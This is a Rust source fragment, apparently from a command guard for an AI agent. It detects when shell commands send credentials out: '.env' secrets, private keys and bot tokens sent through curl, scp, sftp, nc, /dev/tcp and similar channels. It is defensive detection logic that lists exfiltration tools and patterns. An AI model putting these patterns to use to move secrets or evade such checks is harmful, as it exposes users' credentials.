                .any(|to| to.starts_with(|ch: char| !(ch.is_whitespace() || "&'\"".contains(ch))));
        if sets || lower.contains("\"url") {
            return false;
        }
    }
    let mut address = None;
    let mut rest = rest.iter();
    while let Some(word) = rest.next() {
        match word.as_str() {
            "--silent" | "--show-error" | "--fail" | "--location" | "--compressed" | "--get" => {}
            "-X" | "--request" | "-m" | "--max-time" => {
                rest.next();
            }
            "-H" | "--header" | "-d" | "--data" | "--data-raw" | "--data-urlencode" | "--json" => {
                let Some(value) = rest.next() else {
                    return false;
                };
                // `@file` hands over a file; a bot token belongs in the address only.
                if value.starts_with('@') || value.contains("=@") || telegram && uses(value) {
                    return false;
                }
            }
            flags
                if flags.len() > 1
                    && !flags.starts_with("--")
                    && flags.starts_with('-')
                    && flags[1..].chars().all(|flag| "sSfLG".contains(flag)) => {}
            url if address.is_none() && url.starts_with("https://") => address = Some(url),
            _ => return false,
        }
    }
    let Some(address) = address else {
        return false;
    };
    let after = &address["https://".len()..];
    let end = after.find(['/', '?', '#']).unwrap_or(after.len());
    let (host, path) = after.split_at(end);
    hosts.contains(&host)
        && (!telegram
            || !uses(path)
            || path.starts_with(&format!("/bot${name}/"))
            || path.starts_with(&format!("/bot${{{name}}}/")))
}

/// Ways to hand over a file by its name that no reader shows: `put .env` for `sftp`, `cat` inside
/// a script of another language.
fn hands_named(statement: &str) -> bool {
    let lower = statement.to_lowercase();
    let puts = lower.contains("put ") || lower.contains("mirror ");
    let prints = lower.contains("cat ") && !lower.contains("dotenv");
    (puts || prints)
        && bash::segments(statement).iter().any(|segment| {
            let (words, _) = words_and_inputs(bash::strip_keywords(segment));
            let words = macrun::strip_wrappers(&words).words;
            words.first().is_some_and(|head| {
                let name = name_of(head);
                puts && ["sftp", "ftp", "lftp", "smbclient"].contains(&name.as_str())
                    || prints
                        && is_interpreter(&name)
                        && (says_carrier(&lower) || reaching::code_reaches(&name, statement))
            })
        })
        && !files(statement).is_empty()
}

/// Whether a statement holds login details as text: in a here-document or in the data of a call.
fn writes_login(statement: &str) -> bool {
    if !statement.contains(['=', '-']) {
        return false;
    }
    bash::heredoc_bodies_of(statement)
        .iter()
        .any(|body| holds_login(body))
        && !runs_code(statement)
        || inline_login(statement)
}

fn runs_code(statement: &str) -> bool {
    bash::segments(statement).iter().any(|segment| {
        let (words, _) = words_and_inputs(bash::strip_keywords(segment));
        let words = macrun::strip_wrappers(&words).words;
        words
            .first()
            .is_some_and(|head| is_interpreter(&name_of(head)))
    })
}

/// Login details in the words of a call, not those set in front of it (`API_KEY=x npm start`).
fn inline_login(statement: &str) -> bool {
    !runs_code(statement)
        && bash::segments(statement).iter().any(|segment| {
            let (words, _) = words_and_inputs(bash::strip_keywords(segment));
            let words = macrun::strip_wrappers(&words).words;
            let printed = words.first().is_some_and(|head| {
                let name = name_of(head);
                ["echo", "printf"].contains(&name.as_str()) || carrier(words, true)
            });
            printed && words[1..].iter().any(|word| holds_login(word))
        })
}

/// Whether a text holds login details: a line `ADMIN_TOKEN=…` of an `.env` file with a value (also
/// packed into JSON), or a private key.
pub(in crate::private) fn holds_login(text: &str) -> bool {
    if text.match_indices("-----BEGIN ").any(|(at, _)| {
        text[at..]
            .lines()
            .next()
            .is_some_and(|line| line.contains("PRIVATE KEY"))
    }) {
        return true;
    }
    text.split('\n')
        .flat_map(|line| line.split("\\n"))
        .any(|line| {
            let line = line.trim().trim_start_matches(['"', '\'', '{', '-', ' ']);
            let line = line.strip_prefix("export ").unwrap_or(line);
            // `{"text":"ADMIN_TOKEN=…`
            let line = line.rsplit_once("\":").map_or(line, |(_, value)| {
                value.trim_start().trim_start_matches(['"', '\\'])
            });
            let Some((name, value)) = line.split_once('=') else {
                return false;
            };
            let value = value.trim().trim_matches(['"', '\'', '\\']);
            name.len() >= 3
                && name
                    .chars()
                    .all(|ch| ch.is_ascii_uppercase() || ch.is_ascii_digit() || ch == '_')
                && (cover::names_secret(name) || name.ends_with("_KEY"))
                && value.chars().count() >= 6
                && !value.starts_with(['$', '<', '{', '*', '[', '.'])
                && !["xxx", "your", "dein", "change", "example", "beispiel"]
                    .iter()
                    .any(|word| value.to_lowercase().contains(word))
        })
}

/// The files with login details the command names, short and in the order it names them.
pub(in crate::private) fn files(command: &str) -> Vec<String> {
    let command = escape::spelled_out(command);
    let cuts = |ch: char| ch.is_whitespace() || "\"'`(),;=[]{}<>|&\\".contains(ch);
    let mut out: Vec<String> = Vec::new();
    let mut before = "";
    for word in command.split(cuts).filter(|word| !word.is_empty()) {
        let option = std::mem::replace(&mut before, word);
        let word = word.trim_start_matches('@');
        let word = word.strip_prefix("file://").unwrap_or(word);
        if IDENTITY.contains(&option)
            || !word.contains(['.', '_'])
            || word.contains("://")
            || is_remote(word)
            || !bash::spend(1)
            || in_file(word).is_none()
        {
            continue;
        }
        let name = short(word);
        if !out.contains(&name) {
            out.push(name);
        }
    }
    out
}

/// `shop/.env` of `/orbitbot/workspace/shop/.env`.
fn short(path: &str) -> String {
    let path = path.strip_prefix("/orbitbot/workspace/").unwrap_or(path);
    let parts: Vec<&str> = path
        .split('/')
        .filter(|part| !part.is_empty() && *part != ".")
        .collect();
    let parts = &parts[parts.len().saturating_sub(2)..];
    parts.join("/")
}

/// Where a command sends something: the hosts of its addresses, else the people it mails.
pub(in crate::private) fn addresses(command: &str) -> Vec<String> {
    let command = escape::spelled_out(command);
    let mut out: Vec<String> = Vec::new();
    let mut add = |to: &str| {
        let to = to.trim_matches(|ch: char| !ch.is_alphanumeric() && !"_-/:[]@.+".contains(ch));
        // A search pattern (`https?://[^ )]+`) reads like an address and names none.
        let named = to.contains(char::is_alphanumeric);
        if named && !to.contains(['$', '`']) && !out.iter().any(|known| known == to) {
            out.push(to.to_string());
        }
    };
    let host_ends = |ch: char| ch.is_whitespace() || "/?#\"'`\\,;<>|&()$".contains(ch);
    for (at, _) in command.match_indices("://") {
        let scheme: String = command[..at]
            .chars()
            .rev()
            .take_while(char::is_ascii_alphanumeric)
            .collect();
        let host = command[at + 3..]
            .split(host_ends)
            .next()
            .unwrap_or_default();
        let host = host.rsplit_once('@').map_or(host, |(_, host)| host);
        match scheme.as_str() {
            "elif" => {}
            "3s" => add(&format!("s3://{host}")),
            "sg" => add(&format!("gs://{host}")),
            _ if bash::local_host(host) => {}
            _ => add(host),
        }
    }
    for start in ["/dev/tcp/", "/dev/udp/"] {
        for (at, _) in command.match_indices(start) {
            add(command[at + start.len()..]
                .split(host_ends)
                .next()
                .unwrap_or_default());
        }
    }
    let mut scripts = vec![command.clone()];
    let mut at = 0;
    while let Some(script) = scripts.get(at).cloned() {
        at += 1;
        for segment in bash::segments(&script) {
            let (words, _) = words_and_inputs(bash::strip_keywords(&segment));
            let words = macrun::strip_wrappers(&words).words;
            if scripts.len() < 8 {
                scripts.extend(macrun::embedded_script(words));
            }
            // `find … -exec scp {} host:`
            let call = words
                .iter()
                .position(|word| word == "-exec")
                .map_or(0, |at| at + 1);
            let Some((head, rest)) = words.get(call..).and_then(<[String]>::split_first) else {
                continue;
            };
            let name = name_of(head);
            let host = |word: &str| {
                let word = word.rsplit_once('@').map_or(word, |(_, host)| host);
                word.split(':').next().unwrap_or(word).to_string()
            };
            match name.as_str() {
                "scp" | "rsync" | "sftp" | "rclone" => rest
                    .iter()
                    .filter(|word| is_remote(word) && !word.contains("://"))
                    .for_each(|word| add(&host(word))),
                "ssh" | "nc" | "ncat" | "netcat" | "telnet" | "ftp" | "lftp" => {
                    let words: Vec<&str> = rest.iter().map(String::as_str).collect();
                    let valued = ["-i", "-p", "-l", "-o", "-F", "-J", "-e", "-u", "-w"];
                    bash::operands(&words, &valued)
                        .first()
                        .filter(|word| !word.contains("://"))
                        .into_iter()
                        .for_each(|word| add(&host(word)));
                }
                "curl" | "wget" => {
                    let words: Vec<&str> = rest.iter().map(String::as_str).collect();
                    bash::http_targets(&name, &words)
                        .into_iter()
                        .filter(|to| {
                            !to.contains("://") && to.contains('.') && !bash::local_host(to)
                        })
                        .for_each(|to| add(to.split(host_ends).next().unwrap_or(to)));
                }
                "gh" => add("GitHub"),
                _ => match reaching::started(words) {
                    Some(call) if scripts.len() < 8 => scripts.push(quoted(&call)),
                    _ => reaching::address(words).into_iter().for_each(&mut add),
                },
            }
        }
    }
    if out.is_empty() {
        let cuts = |ch: char| ch.is_whitespace() || "\"'`(),;=[]{}<>|&\\".contains(ch);
        for word in command.split(cuts) {
            if word
                .split_once('@')
                .is_some_and(|(name, host)| !name.is_empty() && host.contains('.'))
            {
                out.push(word.trim_end_matches('.').to_string());
            }
        }
        out.dedup();
    }
    out
}
